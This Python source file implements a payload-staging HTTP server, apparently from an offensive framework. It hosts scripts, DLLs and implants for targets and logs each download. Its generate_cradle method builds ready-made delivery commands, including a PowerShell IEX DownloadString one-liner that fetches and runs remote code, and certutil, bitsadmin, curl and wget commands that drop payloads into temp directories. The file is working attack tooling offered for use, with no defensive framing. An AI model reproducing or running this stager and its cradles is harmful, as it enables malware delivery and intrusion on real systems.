"""Payload Stager — Lightweight HTTP server for staging payloads.

Serves scripts, DLLs, and implants to targets via HTTP.
Auto-generates download cradles for delivery.
"""

from __future__ import annotations

import http.server
import os
import threading
from datetime import datetime
from pathlib import Path
from typing import Any

from bishma.utils import agent_log, info, success, warning


class PayloadStager:
    """HTTP payload staging server.

    Serves files from a staging directory over HTTP. Generates
    download cradles (PowerShell, certutil, curl/wget) for target delivery.
    """

    def __init__(
        self,
        staging_dir: str | Path = "./payloads/staged",
        host: str = "0.0.0.0",
        port: int = 8443,
    ) -> None:
        self.staging_dir = Path(staging_dir)
        self.host = host
        self.port = port
        self.server: http.server.HTTPServer | None = None
        self._thread: threading.Thread | None = None
        self.download_log: list[dict[str, Any]] = []

    def _ensure_staging_dir(self) -> None:
        """Create staging directory if it doesn't exist."""
        self.staging_dir.mkdir(parents=True, exist_ok=True)

    def start(self) -> None:
        """Start the HTTP stager server in a background thread."""
        self._ensure_staging_dir()

        # Custom handler that logs downloads
        stager = self

        class StagerHandler(http.server.SimpleHTTPRequestHandler):
            def __init__(self, *args: Any, **kwargs: Any) -> None:
                super().__init__(*args, directory=str(stager.staging_dir), **kwargs)

            def do_GET(self) -> None:
                stager.download_log.append({
                    "timestamp": datetime.utcnow().isoformat(),
                    "client": self.client_address[0],
                    "path": self.path,
                    "user_agent": self.headers.get("User-Agent", ""),
                })
                agent_log(
                    "vyasa",
                    f"Payload downloaded: {self.path} by {self.client_address[0]}",
                )
                super().do_GET()

            def log_message(self, format: str, *args: Any) -> None:
                pass  # Suppress default logging

        self.server = http.server.HTTPServer((self.host, self.port), StagerHandler)
        self._thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self._thread.start()

        success(f"Payload stager listening on http://{self.host}:{self.port}")
        agent_log("vyasa", f"Staging directory: {self.staging_dir.resolve()}")

    def stop(self) -> None:
        """Stop the stager server."""
        if self.server:
            self.server.shutdown()
            info("Payload stager stopped")

    def stage_file(self, source: str | Path, filename: str = "") -> str:
        """Stage a file for download.

        Args:
            source: Path to the source file.
            filename: Optional filename override.

        Returns:
            URL to download the staged file.
        """
        self._ensure_staging_dir()
        source_path = Path(source)

        if not source_path.exists():
            warning(f"Source file not found: {source}")
            return ""

        dest_name = filename or source_path.name
        dest = self.staging_dir / dest_name

        # Copy file to staging directory
        import shutil
        shutil.copy2(source_path, dest)

        url = f"http://{self.host}:{self.port}/{dest_name}"
        agent_log("vyasa", f"Staged: {dest_name} → {url}")
        return url

    def stage_content(self, content: str, filename: str) -> str:
        """Stage inline content (script, code) as a file.

        Args:
            content: Script/code content.
            filename: Filename for the staged file.

        Returns:
            URL to download the staged file.
        """
        self._ensure_staging_dir()
        dest = self.staging_dir / filename
        dest.write_text(content, encoding="utf-8")

        url = f"http://{self.host}:{self.port}/{filename}"
        agent_log("vyasa", f"Staged script: {filename} → {url}")
        return url

    def generate_cradle(self, filename: str, method: str = "powershell") -> str:
        """Generate a download cradle for payload delivery.

        Args:
            filename: Staged filename.
            method: Download method (powershell, certutil, curl, wget, bitsadmin).

        Returns:
            Download cradle command string.
        """
        url = f"http://{self.host}:{self.port}/{filename}"

        cradles = {
            "powershell": (
                f"IEX (New-Object Net.WebClient).DownloadString('{url}')"
            ),
            "powershell_file": (
                f"(New-Object Net.WebClient).DownloadFile('{url}', "
                f"'C:\\Windows\\Temp\\{filename}')"
            ),
            "certutil": (
                f"certutil -urlcache -split -f {url} "
                f"C:\\Windows\\Temp\\{filename}"
            ),
            "curl": f"curl -o /tmp/{filename} {url}",
            "wget": f"wget -O /tmp/{filename} {url}",
            "bitsadmin": (
                f"bitsadmin /transfer job /download /priority high "
                f"{url} C:\\Windows\\Temp\\{filename}"
            ),
        }

        cradle = cradles.get(method, cradles["curl"])
        agent_log("vyasa", f"Generated {method} cradle for {filename}")
        return cradle

    def list_staged(self) -> list[str]:
        """List all staged files."""
        self._ensure_staging_dir()
        return [f.name for f in self.staging_dir.iterdir() if f.is_file()]
